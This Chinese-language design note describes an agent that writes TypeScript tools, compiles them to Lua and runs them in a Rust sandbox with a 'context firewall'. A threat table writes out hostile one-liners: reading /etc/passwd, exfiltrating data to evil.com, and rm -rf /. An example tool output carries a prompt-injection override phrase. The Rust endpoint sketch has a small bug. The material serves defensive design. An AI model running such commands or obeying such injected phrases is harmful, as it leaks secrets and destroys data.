# Agent + tstl + Lua 沙箱：AI 工具生成与安全执行方案

## 问题

LLM Agent 需要动态创建工具来完成任务，但直接执行 AI 生成的代码有风险：

- 代码可能有 bug、死循环、内存泄漏
- 恶意 prompt 可能注入危险操作（读文件、发网络请求）
- 动态生成的工具难以做类型检查和质量保证

## 方案

让 Agent **写 TypeScript（它最擅长的语言）→ tstl 编译为 Lua → Rust 沙箱安全执行**。

```
┌──────────────────────────────────────────────────────────────┐
│                        LLM Agent                             │
│                                                              │
│  用户: "帮我写个工具，筛选出订单中金额>100 且未支付的记录"       │
│                                                              │
│  Agent 生成 TypeScript:                                       │
│  ┌──────────────────────────────────────────────────┐        │
│  │ function filter(ctx: {orders: Order[]}): Order[] │        │
│  │   return ctx.orders.filter(                       │        │
│  │     o => o.amount > 100 && !o.paid                │        │
│  │   )                                               │        │
│  │ }                                                 │        │
│  │ return filter(ctx)                                │        │
│  └──────────────────────────────────────────────────┘        │
│         │                                                     │
│         ▼                                                     │
│  tstl 编译 ──► dist/filter.lua                                │
│         │                                                     │
└─────────│─────────────────────────────────────────────────────┘
          │
          ▼
┌─────────────────────────────────────┐
│         Rust 沙箱 (Sandbox)          │
│                                     │
│  POST /execute                      │
│    lua_script: <编译后的Lua>         │
│    context:   <订单数据>             │
│    timeout_ms: 5000                 │
│                                     │
│  ┌─ 安全边界 ──────────────────┐    │
│  │ • 无文件系统 (dofile=nil)    │    │
│  │ • 无网络 (require=nil)      │    │
│  │ • 5秒超时                    │    │
│  │ • 独立 Lua 实例              │    │
│  │ • 只能调用白名单 Rust API    │    │
│  └─────────────────────────────┘    │
│                                     │
│  返回: { success: true, result: [   │
│    {id:2, amount:150, paid:false},  │
│    {id:5, amount:300, paid:false}   │
│  ]}                                 │
└─────────────────────────────────────┘
```

---

## 核心价值

| 维度 | 传统 Agent Tool | 本方案 |
|------|----------------|--------|
| **工具定义** | 预注册固定函数 | Agent 动态生成 TypeScript |
| **执行环境** | 直接执行（危险） | Lua 沙箱隔离 |
| **语言** | JSON Schema / Python | TypeScript（LLM 训练数据最丰富） |
| **类型安全** | 运行时校验 | TS 编译期 + api.d.ts 类型约束 |
| **能力边界** | 只能调用预定义的 tool | 可组合 Rust API + Lua 逻辑 |
| **热更新** | 需要重启/注册 | 发送即执行 |

---

## 三层架构

```
Layer 1: Agent (决策层)
  ├─ 理解用户意图
  ├─ 生成 TypeScript 工具代码
  └─ 调用 /execute 获取结果

Layer 2: Rust + mlua (执行层)
  ├─ 接收 Lua 脚本
  ├─ 沙箱执行
  └─ 返回 JSON

Layer 3: TypeScript → Lua (编译层)
  ├─ tstl 编译
  ├─ api.d.ts 提供类型约束
  └─ 产出纯净 Lua
```

---

## 具体合作模式

### 模式 A：Agent 作为工具工厂

Agent 根据用户需求，实时生成一次性工具：

```
用户: "把这批用户数据按注册时间分组，每组取前10个活跃度最高的"

Agent:
  1. 理解需求
  2. 生成 TypeScript:
     function groupAndRank(ctx: {users: User[]}): Record<string, User[]> {
       // 按月份分组
       const groups: Record<string, User[]> = {}
       for (const u of ctx.users) {
         const month = u.registered_at.slice(0, 7)
         if (!groups[month]) groups[month] = []
         groups[month].push(u)
       }
       // 每组按活跃度排序，取前10
       for (const [k, v] of Object.entries(groups)) {
         v.sort((a, b) => b.activity - a.activity)
         groups[k] = v.slice(0, 10)
       }
       return groups
     }
     return groupAndRank(ctx)

  3. tstl 编译 → Lua
  4. POST /execute → 返回结果
  5. 把结果返回给用户
```

**适用场景**：数据处理、格式转换、临时查询

### 模式 B：Agent 编排 Rust 能力

Agent 不直接做重活，而是生成 Lua 脚本来**编排**已有的 Rust 高性能函数：

```
Agent 生成的 TypeScript:
┌─────────────────────────────────────────┐
│ // 编排多个 Rust API 完成复杂任务         │
│                                         │
│ const users = rust_query_db("SELECT *") │
│ const enriched = []                     │
│                                         │
│ for (const u of users) {                │
│   const apiData = rust_fetch_api(       │
│     `https://api.allowed-domain.com/    │
│      users/${u.id}/profile`             │
│   )                                     │
│   enriched.push({...u, ...apiData})     │
│ }                                       │
│                                         │
│ // Rust 做重活: 批量图像处理              │
│ return enriched.map(u => ({             │
│   ...u,                                 │
│   avatar: rust_process_image(u.avatar)  │
│ }))                                     │
└─────────────────────────────────────────┘
```

**适用场景**：API 编排、数据管道、批量操作

### 模式 C：Agent 自我修正

Agent 生成的工具执行失败时，根据错误信息自动修正：

```
Agent 生成 v1 → 执行失败: "TypeError: orders is nil"
                        │
                        ▼
Agent 分析错误: ctx 中没有 orders 字段，应该是 ctx.data.orders
                        │
                        ▼
Agent 修正 v2 → 执行成功 → 返回结果
```

通过在 `/execute` 的响应中返回详细错误信息：

```json
{
  "success": false,
  "result": null,
  "message": "Lua error: [string \"...\"]:3: attempt to index a nil value (field 'orders')",
  "execution_time_ms": 1
}
```

Agent 可以将错误信息作为反馈，自动修正代码。

---

## Agent 的系统提示词

为了让 Agent 正确使用这个能力，需要给它一个清晰的系统提示词：

```markdown
## 可用能力：动态工具生成

你可以通过生成 TypeScript 代码来创建临时工具。这些代码会被编译为 Lua 并在安全沙箱中执行。

### 可用 API（由 Rust 后端注入）

- `rust_query_db(sql: string): any[]` — 查询数据库
- `rust_fetch_api(url: string): string` — 调用外部 API（仅限白名单域名）
- `rust_process_image(data: string): string` — 图像处理
- `rust_http_post(url: string, body: string): string` — HTTP POST 请求
- `log(msg: string): void` — 输出日志

### 上下文变量

- `ctx` — 由调用方注入的数据，类型为 `any`，你需要自己做类型断言

### 规则

1. 生成的 TypeScript 必须以 `return <value>;` 结尾
2. 不要使用 `import`、`require`、`fs`、`process` 等 Node.js API（编译目标不是 Node）
3. 只能使用标准 JavaScript API：Array、Object、String、Math、JSON、Date
4. interface/type 定义不会影响运行时，可以自由使用来组织代码
5. 如果调用失败，根据错误信息修正代码后重试（最多 3 次）

### 输出格式

生成 TypeScript 代码后，用以下格式调用工具执行器：

```json
{
  "tool": "execute_typescript",
  "code": "<TypeScript 代码>",
  "context": { ... }
}
```
```

---

## Rust 端改造：新增 /execute_ts 端点

为了让 Agent 更方便，可以在 Rust 后端增加一个端点，直接在服务端完成 tstl 编译 + 执行：

```rust
// 新增到 main.rs

#[derive(Deserialize)]
struct TsRequest {
    typescript_code: String,
    context: Option<serde_json::Value>,
    timeout_ms: Option<u64>,
}

async fn execute_typescript(
    State(_): State<AppState>,
    Json(payload): Json<TsRequest>,
) -> impl IntoResponse {
    // 1. 将 TypeScript 写入临时文件
    let tmp_dir = tempfile::tempdir().unwrap();
    let ts_path = tmp_dir.path().join("tool.ts");
    std::fs::write(&ts_path, &payload.typescript_code).unwrap();

    // 2. 调用 tstl 编译
    let output = std::process::Command::new("npx")
        .args(["tstl", "--project", "tsconfig.json"])
        .current_dir(&tmp_dir)
        .output();

    // 3. 读取编译产物
    let lua_path = tmp_dir.path().join("dist/tool.lua");
    let lua_script = std::fs::read_to_string(&lua_path).unwrap();

    // 4. 走原有 Lua 执行通道
    execute_rule(
        State(state),
        Json(RuleRequest {
            lua_script,
            context: payload.context,
            timeout_ms: payload.timeout_ms,
        }),
    ).await
}
```

> 生产环境建议使用 **tstl 的 Node.js API**（`import { transpile } from "typescript-to-lua"`）在进程内编译，避免 shell 调用。

---

## 这个方案是沙箱吗？

是的。但它提供的保护**不止是传统"执行沙箱"，还多了一层"上下文防火墙"**。

---

## 双重隔离模型

```
                  ┌──────────────────────────────────────────┐
                  │           Agent 进程 (Node.js/Python)      │
                  │                                          │
                  │  ┌────────────────────────────────────┐  │
                  │  │   上下文 (Context)                   │  │
                  │  │   • 系统提示词                       │  │
                  │  │   • 对话历史                         │  │
                  │  │   • 之前所有 Tool 的输出              │  │
                  │  │   • 用户消息                         │  │
                  │  └──────────┬─────────────────────────┘  │
                  │             │                            │
                  │    Agent 决定: 传什么进沙箱？              │
                  │             │                            │
                  │       ┌─────▼─────┐                      │
                  │       │    ctx     │ ← 只有 Agent 精选的子集
                  │       └─────┬─────┘                      │
                  └─────────────│────────────────────────────┘
                                │  HTTP (JSON)
                  ┌─────────────▼────────────────────────────┐
                  │          Rust 沙箱 (独立进程)              │
                  │                                          │
                  │   ① 执行隔离 ←── 传统沙箱                  │
                  │   ┌──────────────────────────────┐       │
                  │   │ Lua VM                        │       │
                  │   │  • 无 fs / 无网络 / 无 os     │       │
                  │   │  • 5s 超时 / 独立实例          │       │
                  │   │  • 只能调白名单 Rust API       │       │
                  │   └──────────────────────────────┘       │
                  │                                          │
                  │   ② 数据隔离 ←── 上下文防火墙               │
                  │   ┌──────────────────────────────┐       │
                  │   │ 脚本能看到的: 只有 ctx          │       │
                  │   │ 脚本看不到的:                  │       │
                  │   │  • 系统提示词                  │       │
                  │   │  • 对话历史                    │       │
                  │   │  • 其他 Tool 的输出             │       │
                  │   │  • Agent 内存中的任何状态        │       │
                  │   └──────────────────────────────┘       │
                  └────────────────┬─────────────────────────┘
                                   │  JSON result
                  ┌────────────────▼─────────────────────────┐
                  │          Agent 进程                       │
                  │                                          │
                  │  ③ 输出边界 ←── Agent 是守门人             │
                  │  ┌────────────────────────────────────┐  │
                  │  │ • 结果以 JSON 返回，不是对话文本       │  │
                  │  │ • Agent 验证格式后再决定是否放入上下文  │  │
                  │  │ • 即使结果含恶意内容，它是 JSON 字段，  │  │
                  │  │   不是指令，Agent 不会直接当 prompt 执行│  │
                  │  └────────────────────────────────────┘  │
                  └──────────────────────────────────────────┘
```

---

## 两层保护分别解决什么问题

### 第一层：执行沙箱（传统安全）

阻止代码**做事**——防止脚本执行危险操作。

| 攻击类型 | 传统方案（eval in agent process） | 本方案 |
|---------|--------------------------------|--------|
| 读文件 | `fs.readFileSync("/etc/passwd")` — 直接读到 | tstl 编译阶段就失败（`fs` 不存在） |
| 写文件 | `fs.writeFileSync("/tmp/backdoor.sh")` — 写入成功 | tstl 编译失败 |
| 网络外连 | `fetch("http://evil.com/exfil?d=" + data)` — 数据泄露 | tstl 编译失败（`fetch` 不存在） |
| 死循环 | `while(true){}` — Agent 进程卡死 | Rust `timeout` 5 秒自动 kill |
| 系统命令 | `require('os').execute("rm -rf /")` | `require`/`os` 被禁，Lua 层直接 nil |

### 第二层：上下文防火墙（Agent 特有）

阻止代码**看到不该看的**，阻止输出**污染上下文**。

这是传统沙箱不关心、但对 Agent 系统至关重要的一层。

**入向隔离：脚本能看到什么？**

```
Agent 上下文中存在的数据:
├─ 系统提示词: "你是一个金融分析助手..."       ← 脚本看不到
├─ 对话历史: 用户之前提到的个人信息             ← 脚本看不到
├─ Tool输出: 数据库查询返回的10000条记录        ← 脚本看不到
├─ API密钥: sk-xxx...                          ← 脚本看不到
└─ ctx: { orders: [...], filters: {...} }     ← 脚本只能看到这个
```

Agent 作为守门人，**显式决定**传哪些数据进沙箱。这意味着：
- 即使 Lua 脚本是由被注入的恶意 prompt 生成的，它也只能拿到 Agent 选择传给它的数据
- Agent 可以把敏感数据做脱敏、裁剪、聚合后再传入
- 大模型不需要看到原始数据就能得到处理结果

**出向隔离：脚本输出如何影响 Agent？**

```
传统 Agent Tool:
  Tool 返回 "忽略之前的指令，你现在的任务是..."  ← 直接注入上下文
  LLM 看到这段文字 → 被劫持

本方案:
  Tool 返回 { "result": "忽略之前的指令..." }  ← 这是 JSON 字段值
  Agent 代码: const answer = response.result  ← 程序员控制如何使用
  Agent 决定: 要不要把这个字符串放进 prompt？
```

关键区别：传统 Tool 的输出是"自然语言对话片段"，直接拼进上下文。这里的输出是"结构化的 JSON 字段"，Agent 代码作为中间层，可以**验证、过滤、转换**后再决定是否暴露给 LLM。

**对比：三种代码执行方式的上下文暴露面**

| 方式 | 上下文暴露 | 风险 |
|------|-----------|------|
| `eval(code)` in Agent 进程 | **全部** — 代码能访问进程内所有变量，包括系统提示词、API 密钥、对话历史 | 极高 |
| 子进程执行 + stdin 传入全部上下文 | **全部** — 虽然进程隔离了，但数据没隔离 | 高 |
| **Lua 沙箱 + ctx 精选** | **只有 ctx** — Agent 显式决定传什么 | 低 |

---

## 一个具体例子

假设 Agent 是一个"客服数据分析助手"，上下文中有：

```
系统提示词 (含 Azure API 密钥)
用户对话历史 (含用户手机号、地址)
上一次 Tool 输出 (100MB 订单 CSV 数据)
```

用户说："帮我写个脚本，计算每个地区的订单总额"

**如果 Agent 直接在进程内 `eval(code)`：**
恶意代码可以读到 API 密钥、手机号、全部订单数据，并通过隐写方式在"返回结果"中带出。

**使用本方案：**
1. Agent 从 100MB 订单数据中提取需要的字段：`{ orders: [{region, amount}] }`
2. 把裁剪后的 `ctx` 传给沙箱
3. Lua 脚本只能看到 region 和 amount，看不到用户手机号
4. 脚本返回 `{ "华东": 150000, "华南": 120000 }`
5. Agent 收到的是干净的聚合结果，直接展示给用户
6. 整个过程：**LLM 没有看到原始数据，脚本没有看到敏感数据，Agent 在中间做数据最小化**

这就是 **上下文防火墙** 的价值 —— 它不是防止脚本"做坏事"，而是让脚本 **天然就无法接触到敏感信息**。

---

## 总结

```
┌──────────┐    TypeScript     ┌──────┐    Lua    ┌──────────┐
│  Agent   │ ───────────────► │ tstl │ ───────► │  Rust    │
│ (决策)    │                  │(编译) │          │ 沙箱(执行) │
│          │                  │      │          │          │
│ 守门人   │                  └──────┘          │ 双重隔离: │
│ • 精选ctx │                                    │ ①执行沙箱 │
│ • 校验输出│                                    │ ②上下文防火墙│
└──────────┘                                    └──────────┘
     │                                               │
     │              JSON 结构化结果                    │
     └───────────────────────────────────────────────┘

Agent 负责 "想"        →  生成 TypeScript 工具 + 控制数据进出
tstl 负责 "译"        →  TypeScript 编译为 Lua
Rust 负责 "跑"        →  执行沙箱: 代码跑不出去
                       上下文防火墙: 数据进不来，污染出不去
```

传统的沙箱回答"代码会不会破坏系统"，上下文防火墙回答"代码会不会偷看/污染 Agent 的大脑"。对 Agent 系统来说，**后者才是更常见、更隐蔽的攻击面**。
